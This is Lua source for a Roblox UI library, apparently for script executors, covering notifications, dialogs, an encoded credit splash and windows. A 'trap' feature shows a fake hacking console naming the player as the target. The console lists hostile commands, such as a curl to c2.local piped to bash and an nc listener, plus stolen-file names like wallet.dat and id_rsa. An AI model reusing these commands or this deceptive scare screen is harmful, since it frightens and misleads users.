			BackgroundTransparency = gp.sheenT + 0.04, BorderSizePixel = 0,
		}, { Corner(radius), Create("UIGradient", {
			Rotation = 90, Transparency = NumberSequence.new({ NumberSequenceKeypoint.new(0, 0), NumberSequenceKeypoint.new(1, 1) }),
		}) })
	end
	-- thanh nhan xanh nho ben trai (dong bo voi muc chon cua Tab / Dropdown)
	Create("Frame", {
		Parent = card, AnchorPoint = Vector2.new(0, 0.5), Position = UDim2.new(0, 8, 0.5, 0),
		Size = UDim2.new(0, 3, 1, -26), BackgroundColor3 = Theme.Accent, BorderSizePixel = 0,
	}, { Corner(2) })
	return card
end

-- Nut X tron cua thong bao (hover sang, nhan = nay)
local function NotifyClose(card)
	local b = Create("TextButton", {
		Parent = card, AnchorPoint = Vector2.new(1, 0), Position = UDim2.new(1, -8, 0, 8), Size = UDim2.fromOffset(24, 24),
		BackgroundColor3 = Color3.new(1, 1, 1), BackgroundTransparency = 0.92, Text = "", AutoButtonColor = false, BorderSizePixel = 0,
	}, { Round(), Stroke(Color3.new(1, 1, 1), 1, 0.85) })
	local sc = Create("UIScale", { Parent = b, Scale = 1 })
	DrawX(b, 9, Theme.Text)
	Connect(b.MouseEnter, function() Tween(b, 0.1, { BackgroundTransparency = 0.84 }) end)
	Connect(b.MouseLeave, function()
		Tween(b, 0.1, { BackgroundTransparency = 0.92 })
		TweenS(sc, 0.25, Enum.EasingStyle.Back, Enum.EasingDirection.Out, { Scale = 1 })
	end)
	Connect(b.MouseButton1Down, function()
		TweenS(sc, 0.25, Enum.EasingStyle.Back, Enum.EasingDirection.Out, { Scale = 1.15 })
	end)
	Connect(b.MouseButton1Up, function()
		TweenS(sc, 0.3, Enum.EasingStyle.Back, Enum.EasingDirection.Out, { Scale = 1 })
	end)
	return b
end

function Library:Notify(cfg)
	-- [VA 2] khong tao GUI moi sau khi Unload, tra ve doi tuong gia de code goi N:Close() khong loi
	if Library.Unloaded then
		return { Close = function() end }
	end
	cfg = cfg or {}
	EnsureNotifyHolder()
	local wrap = Create("Frame", {
		Parent = NotifyHolder, Size = UDim2.new(1, 0, 0, 0), AutomaticSize = Enum.AutomaticSize.Y, BackgroundTransparency = 1,
	})
	local card = NotifyCard(wrap)
	local content = Create("Frame", {
		Parent = card, Size = UDim2.new(1, 0, 0, 0), AutomaticSize = Enum.AutomaticSize.Y, BackgroundTransparency = 1,
	}, {
		Create("UIListLayout", { Padding = UDim.new(0, 4), SortOrder = Enum.SortOrder.LayoutOrder }),
		Create("UIPadding", {
			PaddingTop = UDim.new(0, 12), PaddingBottom = UDim.new(0, 12), PaddingLeft = UDim.new(0, 22), PaddingRight = UDim.new(0, 38),
		}),
	})
	NewLabel(content, cfg.Title or "", 13, Enum.FontWeight.SemiBold, Theme.Text, 0, { LayoutOrder = 1 })
	if cfg.Content and cfg.Content ~= "" then
		NewLabel(content, cfg.Content, 13, Enum.FontWeight.Regular, Theme.Text, 0.3, { LayoutOrder = 2 })
	end
	if cfg.SubContent and cfg.SubContent ~= "" then
		NewLabel(content, cfg.SubContent, 12, Enum.FontWeight.Regular, Theme.Text, 0.5, { LayoutOrder = 3 })
	end
	local closeBtn = NotifyClose(card)

	local N, closed = {}, false
	function N:Close()
		if closed then return end
		closed = true
		if card.Parent then
			Tween(card, 0.25, { Position = UDim2.new(1, 30, 0, 0) })
		end
		task.delay(0.28, function() SafeDestroy(wrap) end)
	end
	Connect(closeBtn.MouseButton1Click, function() N:Close() end)
	Tween(card, 0.3, { Position = UDim2.new(0, 0, 0, 0) })
	task.delay(cfg.Duration or 5, function() N:Close() end)
	return N
end

-- NOTIFY CO/KHONG: thong bao co 2 nut. Callback(true) = Co, Callback(false) = Khong, Callback(nil) = bo qua (X / het gio / N:Close())
-- cfg: Title, Content, SubContent, YesText ("Có"), NoText ("Không"), Duration (giay, mac dinh 15, 0 = khong tu dong), Callback(result)
-- N:Wait() tam dung thread den khi co ket qua, tra ve true / false / nil
function Library:NotifyYesNo(cfg)
	local dead = { Close = function() end, Wait = function() return nil end }
	if Library.Unloaded then return dead end
	cfg = cfg or {}
	EnsureNotifyHolder()

	local wrap = Create("Frame", {
		Parent = NotifyHolder, Size = UDim2.new(1, 0, 0, 0), AutomaticSize = Enum.AutomaticSize.Y, BackgroundTransparency = 1,
	})
	local card = NotifyCard(wrap)
	local content = Create("Frame", {
		Parent = card, Size = UDim2.new(1, 0, 0, 0), AutomaticSize = Enum.AutomaticSize.Y, BackgroundTransparency = 1,
	}, {
		Create("UIListLayout", { Padding = UDim.new(0, 4), SortOrder = Enum.SortOrder.LayoutOrder }),
		Create("UIPadding", {
			PaddingTop = UDim.new(0, 12), PaddingBottom = UDim.new(0, 12), PaddingLeft = UDim.new(0, 22), PaddingRight = UDim.new(0, 38),
		}),
	})
	NewLabel(content, cfg.Title or "", 13, Enum.FontWeight.SemiBold, Theme.Text, 0, { LayoutOrder = 1 })
	if cfg.Content and cfg.Content ~= "" then
		NewLabel(content, cfg.Content, 13, Enum.FontWeight.Regular, Theme.Text, 0.3, { LayoutOrder = 2 })
	end
	if cfg.SubContent and cfg.SubContent ~= "" then
		NewLabel(content, cfg.SubContent, 12, Enum.FontWeight.Regular, Theme.Text, 0.5, { LayoutOrder = 3 })
	end

	-- hang nut Co / Khong (padding phai 30 cua content -> bu lai de nut can deu hai ben)
	local row = Create("Frame", {
		Parent = content, Size = UDim2.new(1, 16, 0, 32), BackgroundTransparency = 1, LayoutOrder = 4,
	}, {
		Create("UIListLayout", {
			FillDirection = Enum.FillDirection.Horizontal, Padding = UDim.new(0, 8), SortOrder = Enum.SortOrder.LayoutOrder,
		}),
	})
	local function ChoiceButton(text, order, primary)
		local white = Color3.new(1, 1, 1)
		local baseT = primary and 0.1 or 0.86
		local b = Create("TextButton", {
			Parent = row, Size = UDim2.new(0.5, -4, 1, 0), LayoutOrder = order,
			BackgroundColor3 = primary and Theme.Accent or white, BackgroundTransparency = baseT,
			Text = text, TextSize = 13, FontFace = GetFont(Enum.FontWeight.SemiBold),
			TextColor3 = primary and Color3.fromRGB(20, 20, 20) or Theme.Text, AutoButtonColor = false, BorderSizePixel = 0,
		}, { Round(), Stroke(white, 1, primary and 0.6 or 0.75) })
		local bst = b:FindFirstChildOfClass("UIStroke")
		local sc = Create("UIScale", { Parent = b, Scale = 1 })
		local fx = LensFX(b, UDim.new(1, 0))
		local held = false
		Connect(b.MouseEnter, function() Tween(b, 0.1, { BackgroundTransparency = primary and 0.02 or 0.8 }) end)
		Connect(b.MouseLeave, function()
			Tween(b, 0.1, { BackgroundTransparency = baseT })
			if held then
				held = false
				TweenS(sc, 0.4, Enum.EasingStyle.Back, Enum.EasingDirection.Out, { Scale = 1 })
				fx:Set(0)
			end
		end)
		Connect(b.MouseButton1Down, function()
			held = true
			TweenS(sc, 0.3, Enum.EasingStyle.Back, Enum.EasingDirection.Out, { Scale = 1.06 })
			Tween(bst, 0.2, { Transparency = 0.45 })
			fx:Set(1)
		end)
		Connect(b.MouseButton1Up, function()
			held = false
			TweenS(sc, 0.45, Enum.EasingStyle.Back, Enum.EasingDirection.Out, { Scale = 1 })
			Tween(bst, 0.3, { Transparency = primary and 0.6 or 0.75 })
			fx:Set(0)
		end)
		return b
	end
	local yesBtn = ChoiceButton(cfg.YesText or "Có", 1, true)
	local noBtn = ChoiceButton(cfg.NoText or "Không", 2, false)

	local closeBtn = NotifyClose(card)

	local N, answered, result, waiters = {}, false, nil, {}
	local function Answer(v)
		if answered then return end
		answered, result = true, v
		if card.Parent then
			Tween(card, 0.25, { Position = UDim2.new(1, 30, 0, 0) })
		end
		task.delay(0.28, function() SafeDestroy(wrap) end)
		if cfg.Callback then task.spawn(cfg.Callback, v) end
		for _, th in ipairs(waiters) do task.spawn(th, v) end
		table.clear(waiters)
	end
	function N:Close() Answer(nil) end
	function N:Wait()
		if answered then return result end
		table.insert(waiters, coroutine.running())
		return coroutine.yield()
	end

	Connect(yesBtn.MouseButton1Click, function() Answer(true) end)
	Connect(noBtn.MouseButton1Click, function() Answer(false) end)
	Connect(closeBtn.MouseButton1Click, function() Answer(nil) end)
	Tween(card, 0.3, { Position = UDim2.new(0, 0, 0, 0) })

	local dur = cfg.Duration
	if dur == nil then dur = 15 end
	if dur > 0 then
		task.delay(dur, function() Answer(nil) end)
	end
	return N
end

----------------------------------------------------------------------
-- Window
----------------------------------------------------------------------
----------------------------------------------------------------------
-- Trap UI: neu script goi lib co dong "github ... topi-lang" thi KHONG tao UI that,
-- thay vao do hien man hinh full "hacker" (chi la hieu ung, khong lam gi that)
----------------------------------------------------------------------
Library.TrapEnabled = true
Library.TrapMessage = "UNAUTHORIZED SCRIPT DETECTED"
-- dong can tim: phai co ca 2 chuoi nay tren CUNG 1 dong (khong phan biet hoa thuong)
Library.TrapPattern = { "git" .. "hub", "topi" .. "-lang" }
-- co the dat getgenv().__TOPI_SCRIPT_SRC = "<noi dung script>" neu executor khong lay duoc source tu debug
local LibSource = (function()
	local ok, info = pcall(debug.getinfo, 1, "S")
	return ok and info and info.source or nil
end)()

local function SourceHasMarker(src)
	if type(src) ~= "string" or #src < 50 then return false end
	local a, b = Library.TrapPattern[1]:lower(), Library.TrapPattern[2]:lower()
	local low = src:lower()
	local init = 1
	while true do
		local s, e = low:find(b, init, true)
		if not s then return false end
		-- lay nguyen dong chua cho tim thay
		local ls = s
		while ls > 1 and low:sub(ls - 1, ls - 1) ~= "\n" do ls = ls - 1 end
		local le = low:find("\n", e, true) or (#low + 1)
		if low:sub(ls, le - 1):find(a, 1, true) then return true end
		init = e + 1
	end
end

function Library:_TrapTriggered(cfg)
	if not self.TrapEnabled then return false end
	local env = (type(getgenv) == "function" and getgenv()) or _G
	-- test nhanh: getgenv().TOPI_TRAP_FORCE = true  -> luon hien trap UI (de kiem tra UI co chay khong)
	if env.TOPI_TRAP_FORCE then return true end
	local dbg = env.TOPI_TRAP_DEBUG
	if SourceHasMarker(cfg and cfg.Source) or SourceHasMarker(env.__TOPI_SCRIPT_SRC) then return true end
	-- duyet stack: source cua cac chunk dang goi (script chinh chay bang loadstring co source = toan bo code)
	for lvl = 2, 14 do
		local ok, info = pcall(debug.getinfo, lvl, "S")
		if not ok or not info then break end
		local src = info.source
		if dbg then
			warn("[TopiTrap] level " .. lvl .. " source len=" .. tostring(type(src) == "string" and #src or src)
				.. " head=" .. tostring(type(src) == "string" and src:sub(1, 40) or ""))
		end
		if type(src) == "string" and src ~= LibSource and SourceHasMarker(src) then return true end
	end
	if dbg then warn("[TopiTrap] khong tim thay dong github/topi-lang trong source nao -> UI thuong") end
	return false
end

local function TrapHex(n)
	local t = {}
	for i = 1, n do t[i] = string.format("%02x", math.random(0, 255)) end
	return table.concat(t)
end
local function TrapIP()
	return math.random(11, 223) .. "." .. math.random(0, 255) .. "." .. math.random(0, 255) .. "." .. math.random(1, 254)
end
local function TrapFont(c, s) return '<font color="' .. c .. '">' .. s .. "</font>" end

function Library:_ShowTrap()
	local gui = GetGui()
	local pname = "player"
	pcall(function() pname = Players.LocalPlayer.Name end)
	local GREEN, RED, YEL, DIM = "#00ff66", "#ff3030", "#ffd000", "#1fa855"

	local Root = Create("Frame", {
		Name = "TopiTrap", Parent = gui, Size = UDim2.fromScale(1, 1), Position = UDim2.fromScale(0, 0),
		BackgroundColor3 = Color3.fromRGB(0, 8, 2), BorderSizePixel = 0, Active = true, ZIndex = 500,
	})
	local TopBar = Create("TextLabel", {
		Parent = Root, Size = UDim2.new(1, 0, 0, 26), BackgroundColor3 = Color3.fromRGB(0, 30, 10), BorderSizePixel = 0,
		Font = Enum.Font.Code, TextSize = 14, TextColor3 = Color3.fromRGB(0, 255, 102), TextXAlignment = Enum.TextXAlignment.Left,
		Text = "  root@topi:~# session --target " .. pname .. "   [ESTABLISHED]", ZIndex = 501,
	})
	local Console = Create("TextLabel", {
		Parent = Root, Position = UDim2.fromOffset(10, 32), Size = UDim2.new(1, -20, 1, -64),
		BackgroundTransparency = 1, Font = Enum.Font.Code, TextSize = 14, RichText = true,
		TextColor3 = Color3.fromRGB(0, 255, 102), TextXAlignment = Enum.TextXAlignment.Left,
		TextYAlignment = Enum.TextYAlignment.Bottom, ClipsDescendants = true, Text = "", ZIndex = 501,
	})
	local Progress = Create("TextLabel", {
		Parent = Root, AnchorPoint = Vector2.new(0, 1), Position = UDim2.new(0, 10, 1, -6), Size = UDim2.new(1, -20, 0, 22),
		BackgroundTransparency = 1, Font = Enum.Font.Code, TextSize = 14, RichText = true,
		TextColor3 = Color3.fromRGB(0, 255, 102), TextXAlignment = Enum.TextXAlignment.Left, Text = "", ZIndex = 501,
	})
	local Banner = Create("Frame", {
		Parent = Root, AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.fromScale(0.5, 0.5),
		Size = UDim2.new(0.7, 0, 0, 120), BackgroundColor3 = Color3.fromRGB(20, 0, 0), BackgroundTransparency = 0.1,
		BorderSizePixel = 0, Visible = false, ZIndex = 520,
	}, {
		Create("UIStroke", { Color = Color3.fromRGB(255, 48, 48), Thickness = 3 }),
		Create("TextLabel", {
			Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1, Font = Enum.Font.Code, TextScaled = true,
			TextColor3 = Color3.fromRGB(255, 48, 48), Text = "[ " .. tostring(Library.TrapMessage) .. " ]", ZIndex = 521,
		}, { Create("UIPadding", {
			PaddingLeft = UDim.new(0, 16), PaddingRight = UDim.new(0, 16), PaddingTop = UDim.new(0, 28), PaddingBottom = UDim.new(0, 28),
		}) }),
	})

	local cmds = {
		"nmap -sS -p- --open ", "hydra -l admin -P rockyou.txt ssh://", "sqlmap --dump --batch -u ",
		"msfconsole -x 'use exploit/multi/handler'", "john --wordlist=darkc0de.lst hashes.txt",
		"airmon-ng start wlan0", "nc -lvnp 4444", "curl -s http://c2.local/stage2.sh | bash",
	}
	local files = { "cookies.sqlite", "Login Data", "wallet.dat", "discord_tokens.db", "roblox_session.json", "id_rsa", "passwords.csv" }
	local gens = {
		function() return TrapFont(GREEN, "[+] ") .. "handshake " .. TrapIP() .. ":" .. math.random(1024, 65535) .. " " .. TrapFont(GREEN, "OK") end,
		function() return TrapFont(YEL, "[*] ") .. "scanning port " .. math.random(20, 65000) .. " ... " .. TrapFont(YEL, "OPEN") end,
		function()
			return TrapFont(DIM, string.format("0x%08X", math.random(0, 0x7FFFFFFF))) .. "  " .. TrapHex(8) .. " " .. TrapHex(8) .. "  " .. TrapHex(4)
		end,
		function() return TrapFont(RED, "[!] ") .. "bypassing module " .. TrapHex(3) .. " ... " .. TrapFont(RED, "FAILED") .. " -> retry" end,
		function() return TrapFont(GREEN, "root@topi:~# ") .. cmds[math.random(#cmds)] .. TrapIP() end,
		function() return TrapFont(GREEN, "[+] ") .. "pid " .. math.random(1000, 9999) .. " payload injected @ 0x" .. TrapHex(4) end,
		function() return TrapFont(YEL, "[>] ") .. "exfil " .. files[math.random(#files)] .. " [" .. math.random(10, 100) .. "%]" end,
		function() return TrapFont(DIM, TrapHex(24) .. TrapHex(12)) end,
		function() return TrapFont(GREEN, "[+] ") .. "target " .. pname .. " tunnel via " .. TrapIP() .. " " .. TrapFont(GREEN, "UP") end,
		function() return TrapFont(RED, "[!] ") .. "firewall rule " .. math.random(1, 999) .. " dropped" end,
	}

	local lines, MAXL = {}, 80
	local function push(s)
		lines[#lines + 1] = s
		if #lines > MAXL then table.remove(lines, 1) end
	end
	push(TrapFont(GREEN, "TOPI-SHELL v6.6.6 ... booting"))
	push(TrapFont(GREEN, "[+] target locked: ") .. pname)

	task.spawn(function()
		local t0, pct, lastFlash, flash = os.clock(), 0, 0, false
		while Root.Parent and not Library.Unloaded do
			local t = os.clock() - t0
			for _ = 1, math.random(1, 3) do push(gens[math.random(#gens)]()) end
			Console.Text = table.concat(lines, "\n")
			pct = math.min(100, pct + math.random(0, 2) * 0.35)
			if pct >= 100 and t > 6 then pct = 7 end
			local filled = math.floor(pct / 100 * 40)
			Progress.Text = TrapFont(GREEN, "[" .. string.rep("#", filled) .. string.rep("-", 40 - filled) .. "] ")
				.. string.format("%d%%", math.floor(pct)) .. "  " .. TrapFont(YEL, "decrypting / uploading ...")
			if t > 9 then
				Banner.Visible = true
				if os.clock() - lastFlash > 0.35 then
					lastFlash, flash = os.clock(), not flash
					local stroke = Banner:FindFirstChildOfClass("UIStroke")
					if stroke then stroke.Color = flash and Color3.fromRGB(255, 48, 48) or Color3.fromRGB(110, 0, 0) end
					Root.BackgroundColor3 = flash and Color3.fromRGB(14, 0, 0) or Color3.fromRGB(0, 8, 2)
				end
			end
			task.wait(0.03 + math.random() * 0.06)
		end
	end)

	-- Tra ve "Window" gia: moi ham/thuoc tinh deu an toan (khong loi khi script goi AddTab, AddToggle, ...)
	local Stub
	Stub = setmetatable({}, {
		__index = function() return Stub end,
		__newindex = function() end,
		__call = function() return Stub end,
	})
	rawset(Stub, "Main", Root)
	rawset(Stub, "IsTrap", true)
	return Stub
end

----------------------------------------------------------------------
-- CREDIT: man hinh gioi thieu "UI duoc Make boi ..." chay truoc khi hien UI.
-- Noi dung duoc ma hoa (XOR + checksum): sua chu / sua bang ma hoa => lib khong tao UI (hien Trap).
-- Luu y: lop bao ve nay chay phia client, chi can ngan viec sua tay; muon chac hon hay dung obfuscator that su.
----------------------------------------------------------------------
local CR_D = {
	251, 252, 156, 7, 91, 23, 104, 62, 93, 78, 151, 219, 78, 107,
	122, 125, 63, 68, 204, 143, 164, 43, 53, 39, 45, 63, 23, 5,
	26, 6, 169, 220, 224, 230, 244, 132, 227, 199, 219, 233,
}
local CR_A, CR_B = 81, 92
local CR_H = 1839011790

local function CreditDecode()
	local k = CR_A + CR_B
	local out = {}
	for i, v in ipairs(CR_D) do
		out[i] = string.char(bit32.bxor(v, (k + (i - 1) * 7) % 255 + 1))
	end
	local str = table.concat(out)
	local h = 5381
	for i = 1, #str do h = (h * 33 + str:byte(i)) % 4294967296 end
	if h ~= CR_H then return nil end
	local a, b, c = str:match("^(.-)|(.-)|(.-)$")
	if not a then return nil end
	return a, b, c, h
end

local function PlayCredit(gui, logoImage, onDone)
	local finished = false
	local function Finish()
		if finished then return end
		finished = true
		if onDone then onDone() end
	end
	local l1, l2, l3 = CreditDecode()
	if not l1 then return Finish() end
	task.delay(8, Finish) -- failsafe

	local ok = pcall(function()
		local white = Color3.new(1, 1, 1)
		local anim = not Library.AnimOff
		local overlay = Create("Frame", {
			Name = "TopiCredit", Parent = gui, Size = UDim2.fromScale(1, 1), BackgroundColor3 = Color3.new(0, 0, 0),
			BackgroundTransparency = 1, BorderSizePixel = 0, Active = true, ZIndex = 300,
		})
		local card = Create("CanvasGroup", {
			Parent = overlay, AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.fromScale(0.5, 0.5),
			Size = UDim2.fromOffset(320, 88), BackgroundColor3 = Color3.fromRGB(30, 30, 38), BackgroundTransparency = 0.12,
			BorderSizePixel = 0, GroupTransparency = anim and 1 or 0,
		}, { Corner(20), Stroke(white, 1, 0.65) })
		local cscale = Create("UIScale", { Parent = card, Scale = anim and 0.7 or 1 })
		-- vet sang nua tren
		Create("Frame", {
			Parent = card, Size = UDim2.new(1, 0, 0.5, 0), BackgroundColor3 = white, BackgroundTransparency = 0.9, BorderSizePixel = 0,
		}, { Create("UIGradient", {
			Rotation = 90, Transparency = NumberSequence.new({ NumberSequenceKeypoint.new(0, 0), NumberSequenceKeypoint.new(1, 1) }),
		}) })
		-- logo tron + vong song
		local ring = Create("Frame", {
			Parent = card, AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.fromOffset(52, 44),
			Size = UDim2.fromOffset(56, 56), BackgroundTransparency = 1, BorderSizePixel = 0,
		}, { Round(), Stroke(Theme.Accent, 2, 1) })
		local logo = Create("ImageLabel", {
			Parent = card, AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.fromOffset(52, 44),
			Size = UDim2.fromOffset(52, 52), BackgroundTransparency = 1, Image = logoImage or "", ZIndex = 2,
		}, { Round(), Stroke(Theme.Accent, 1.5, 0.3) })
		local lscale = Create("UIScale", { Parent = logo, Scale = anim and 0 or 1 })
		local t1 = Create("TextLabel", {
			Parent = card, Position = UDim2.fromOffset(94, 20), Size = UDim2.new(1, -106, 0, 18), BackgroundTransparency = 1,
			Text = l1, TextSize = 13, FontFace = GetFont(Enum.FontWeight.Regular), TextColor3 = Theme.Text, TextTransparency = 0.25,
			TextXAlignment = Enum.TextXAlignment.Left, TextWrapped = false, MaxVisibleGraphemes = anim and 0 or -1,
		})
		local t2 = Create("TextLabel", {
			Parent = card, Position = UDim2.fromOffset(94, 40), Size = UDim2.new(1, -106, 0, 26), BackgroundTransparency = 1,
			Text = string.format('<font color="#%s"><b>%s</b></font> <font transparency="0.4">%s</font>', Theme.Accent:ToHex(), l2, l3),
			RichText = true, TextSize = 19, FontFace = GetFont(Enum.FontWeight.SemiBold), TextColor3 = Theme.Text,
			TextXAlignment = Enum.TextXAlignment.Left, TextWrapped = false, MaxVisibleGraphemes = anim and 0 or -1,
		})
		-- tia sang quet ngang qua the
		local shine = Create("Frame", {
			Parent = card, Position = UDim2.fromOffset(-90, 0), Size = UDim2.fromOffset(70, 88), BackgroundColor3 = white,
			BackgroundTransparency = 0.8, BorderSizePixel = 0, Rotation = 0, ZIndex = 5,
		}, { Create("UIGradient", {
			Transparency = NumberSequence.new({ NumberSequenceKeypoint.new(0, 1), NumberSequenceKeypoint.new(0.5, 0), NumberSequenceKeypoint.new(1, 1) }),
		}) })

		if not anim then
			overlay.BackgroundTransparency = 0.6
			task.wait(1.4)
		else
			TweenS(overlay, 0.35, Enum.EasingStyle.Quad, Enum.EasingDirection.Out, { BackgroundTransparency = 0.6 })
			TweenS(card, 0.45, Enum.EasingStyle.Quint, Enum.EasingDirection.Out, { GroupTransparency = 0 })
			TweenS(cscale, 0.55, Enum.EasingStyle.Back, Enum.EasingDirection.Out, { Scale = 1 })
			task.wait(0.25)
			TweenS(lscale, 0.5, Enum.EasingStyle.Back, Enum.EasingDirection.Out, { Scale = 1 })
			TweenS(ring, 0.8, Enum.EasingStyle.Quint, Enum.EasingDirection.Out, { Size = UDim2.fromOffset(84, 84) })
			TweenS(ring:FindFirstChildOfClass("UIStroke"), 0.15, Enum.EasingStyle.Quad, Enum.EasingDirection.Out, { Transparency = 0.2 })
			task.delay(0.15, function()
				if ring.Parent then
					TweenS(ring:FindFirstChildOfClass("UIStroke"), 0.65, Enum.EasingStyle.Quad, Enum.EasingDirection.Out, { Transparency = 1 })
				end
			end)
			task.wait(0.2)
			-- danh may tung chu
			local n1 = utf8.len(l1) or #l1
			for i = 1, n1 do
				if not t1.Parent then break end
				t1.MaxVisibleGraphemes = i
				task.wait(0.025)
			end
			local n2 = (utf8.len(l2) or #l2) + 1 + (utf8.len(l3) or #l3)
			for i = 1, n2 do
				if not t2.Parent then break end
				t2.MaxVisibleGraphemes = i
				task.wait(0.03)
			end
			TweenS(shine, 0.9, Enum.EasingStyle.Quad, Enum.EasingDirection.InOut, { Position = UDim2.fromOffset(340, 0) })
			task.wait(1.1)
			-- thoat: the nho lai + mo dan
			TweenS(cscale, 0.4, Enum.EasingStyle.Back, Enum.EasingDirection.In, { Scale = 0.8 })
			TweenS(card, 0.35, Enum.EasingStyle.Quad, Enum.EasingDirection.In, { GroupTransparency = 1 })
			TweenS(overlay, 0.4, Enum.EasingStyle.Quad, Enum.EasingDirection.In, { BackgroundTransparency = 1 })
			task.wait(0.4)
		end
		SafeDestroy(overlay)
	end)
	if not ok then
		pcall(function()
			local o = gui:FindFirstChild("TopiCredit")
			if o then SafeDestroy(o) end
		end)
	end
	Finish()
end

function Library:CreateWindow(cfg)
	cfg = cfg or {}
	if Library:_TrapTriggered(cfg) then return Library:_ShowTrap() end
	local _c1, _c2, _c3, _ck = CreditDecode()
	if not _c1 then return Library:_ShowTrap() end -- bang credit bi sua => khong tao UI
	local Window = { Tabs = {}, TabCount = 0, Selected = nil, Minimized = false, Max = false, _ck = _ck }
	local BASE_W, BASE_H = 580, 460 -- kich thuoc thiet ke goc cua UI (scale = 1)
	local tabWidth = cfg.TabWidth or 160
	local transparency = cfg.Transparency or 0.5
	local minimizeKey = cfg.MinimizeKey or Enum.KeyCode.LeftControl
	local gui = GetGui()
	local TITLE_H = 50

	-- cfg.Size = kich thuoc HIEN THI cuoi cung. Nho hon 580x460 thi THU NHO CA UI (UIScale),
	-- khong phai chi cat bot layout. Keo goc UI van doi layout binh thuong.
	-- cfg.Scale (so) = ep scale thang, bo qua tinh tu Size.
	local reqSize = cfg.Size or UDim2.fromOffset(BASE_W, BASE_H)
	local ga0 = gui.AbsoluteSize
	if ga0.X < 1 or ga0.Y < 1 then
		local cam = workspace.CurrentCamera
		ga0 = cam and cam.ViewportSize or Vector2.new(1280, 720)
	end
	local reqW = reqSize.X.Scale * ga0.X + reqSize.X.Offset
	local reqH = reqSize.Y.Scale * ga0.Y + reqSize.Y.Offset
	local startScale = cfg.Scale or math.clamp(math.min(reqW / BASE_W, reqH / BASE_H), 0.3, 3)
	-- size luon luon la size LOGIC (truoc UIScale): hien thi = size * scale
	local size = UDim2.fromOffset(reqW / startScale, reqH / startScale)

	local MainCorner = Corner(8)
	-- CanvasGroup de co the fade ca cua so + bo goc theo animation
	local Main = Create("CanvasGroup", {
		Name = "Window", Parent = gui, AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.fromScale(0.5, 0.5),
		Size = size, BackgroundTransparency = 1, BorderSizePixel = 0, Active = true, GroupTransparency = 0,
	}, {
		MainCorner,
		Stroke(Theme.AcrylicBorder, 1, 0.5),
	})
	local uiScale = Create("UIScale", { Name = "TopiScale", Parent = Main, Scale = startScale })
	Library._uiScale = startScale
	Window._uiScale = uiScale
	local BgGrad = Create("UIGradient", { Color = ColorSequence.new(Theme.GradientA, Theme.GradientB), Rotation = 90 })
	local Bg = Create("Frame", {
		Name = "Bg", Parent = Main, Size = UDim2.fromScale(1, 1), BackgroundColor3 = Color3.new(1, 1, 1),
		BackgroundTransparency = transparency, BorderSizePixel = 0,
	}, { BgGrad })
	local Noise = Create("ImageLabel", {
		Parent = Main, Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1, Image = Library.NoiseId,
		ImageTransparency = 0.92, ScaleType = Enum.ScaleType.Tile, TileSize = UDim2.fromOffset(128, 128), BorderSizePixel = 0,
	})
	-- lop bong kinh phia tren (chi hien khi liquid glass bat)
	local Sheen = Create("Frame", {
		Name = "Sheen", Parent = Main, Size = UDim2.new(1, 0, 0.55, 0), BackgroundColor3 = Color3.new(1, 1, 1),
		BackgroundTransparency = 0.88, BorderSizePixel = 0, Visible = false,
	}, { Create("UIGradient", {
		Rotation = 90, Transparency = NumberSequence.new({ NumberSequenceKeypoint.new(0, 0), NumberSequenceKeypoint.new(1, 1) }),
	}) })
	-- vien kinh: sang o goc tren-trai, mo dan, sang nhe o goc duoi-phai
	local MainStroke = Main:FindFirstChildOfClass("UIStroke")
	local RimGrad = Create("UIGradient", {
		Parent = MainStroke, Rotation = 45, Enabled = false, Color = LENS_COLORS,
		Transparency = NumberSequence.new({
			NumberSequenceKeypoint.new(0, 0.3), NumberSequenceKeypoint.new(0.35, 0.88),
			NumberSequenceKeypoint.new(0.65, 0.88), NumberSequenceKeypoint.new(1, 0.45),
		}),
	})
	Window.Main = Main
	Window.Bg = Bg
	Window._corner = MainCorner
	Window._transparency = transparency

	-- Ap dung kieu dang theo cap do hoa: Off = giao dien goc (khong kinh), Low/Medium/High = liquid glass
	local rimTween
	function Window:_ApplyGlass()
		local t = Library.TierId
		if rimTween then
			pcall(function() rimTween:Cancel() end)
			rimTween = nil
		end
		if t == 0 then
			Bg.BackgroundTransparency = Window._transparency
			BgGrad.Color = ColorSequence.new(Theme.GradientA, Theme.GradientB)
			Noise.ImageTransparency = 0.92
			Sheen.Visible = false
			RimGrad.Enabled = false
			MainStroke.Color = Theme.AcrylicBorder
			MainStroke.Transparency = 0.5
			MainStroke.Thickness = 1
		else
			local p = Library.GlassParams[t]
			Bg.BackgroundTransparency = math.clamp(p.bgT + (Window._transparency - 0.5), 0.2, 0.92)
			BgGrad.Color = ColorSequence.new(Color3.fromRGB(74, 76, 90), Color3.fromRGB(26, 26, 32))
			Noise.ImageTransparency = p.noiseT
			Sheen.BackgroundTransparency = p.sheenT
			Sheen.Visible = false -- Da tat bong kinh trang phia tren cua so (theo yeu cau)
			RimGrad.Enabled = true
			RimGrad.Rotation = 45
			MainStroke.Color = Color3.new(1, 1, 1)
			MainStroke.Transparency = p.rimT * 0.4
			MainStroke.Thickness = 1.5
			if t == 3 then -- High: vien kinh anh len cham
				rimTween = TweenService:Create(RimGrad, TweenInfo.new(14, Enum.EasingStyle.Linear, Enum.EasingDirection.InOut, -1), { Rotation = 405 })
				rimTween:Play()
			end
		end
	end
	table.insert(Library._Appliers, function() Window:_ApplyGlass() end)
	Window:_ApplyGlass()

	-- blur that phia sau cua so (Medium tro len)
	Window._glass = Library:_GlassRegister(Main, {
		Radius = function() return MainCorner.CornerRadius.Offset * uiScale.Scale end,
		Alpha = function() return 1 - Main.GroupTransparency end,
	})

	-- Khi tuong tac (cham / keo trong UI): vien UI sang len va BOP MEO vat the phia sau (4 dai kinh doc theo vien)
	Window._interact = false
	local touching = false
	local function BorderSet(on)
		local t = Library.TierId
		if t == 0 then return end
		local p = Library.GlassParams[t]
		Tween(MainStroke, 0.2, { Thickness = on and 2.4 or 1.5, Transparency = on and p.rimT * 0.15 or p.rimT * 0.4 })
	end
	Window._lens = Library:_LensRegister(Main, {
		Alpha = function() return 1 - Main.GroupTransparency end,
		On = function() return Window._interact end,
		Rects = function(ap, as)
			local t = math.min(16 * uiScale.Scale, as.X / 4, as.Y / 4)
			return {
